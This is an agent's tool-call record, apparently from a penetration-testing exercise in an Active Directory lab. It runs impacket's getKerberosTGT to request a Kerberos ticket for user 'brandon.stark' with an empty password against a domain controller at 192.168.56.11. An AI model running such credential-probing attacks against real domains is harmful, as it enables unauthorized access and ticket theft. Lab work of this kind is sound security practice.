# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nimport traceback\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\ntry:\n    getKerberosTGT(\"brandon.stark\", \"\", \"NORTH.SEVENKINGDOMS.LOCAL\", b\"\", b\"\", b\"\", \"192.168.56.11\", requestPAC=False)\nexcept Exception as e:\n    traceback.print_exc()\nPY","identifier":"debug_getkerberostgt","timeout":60}}
```

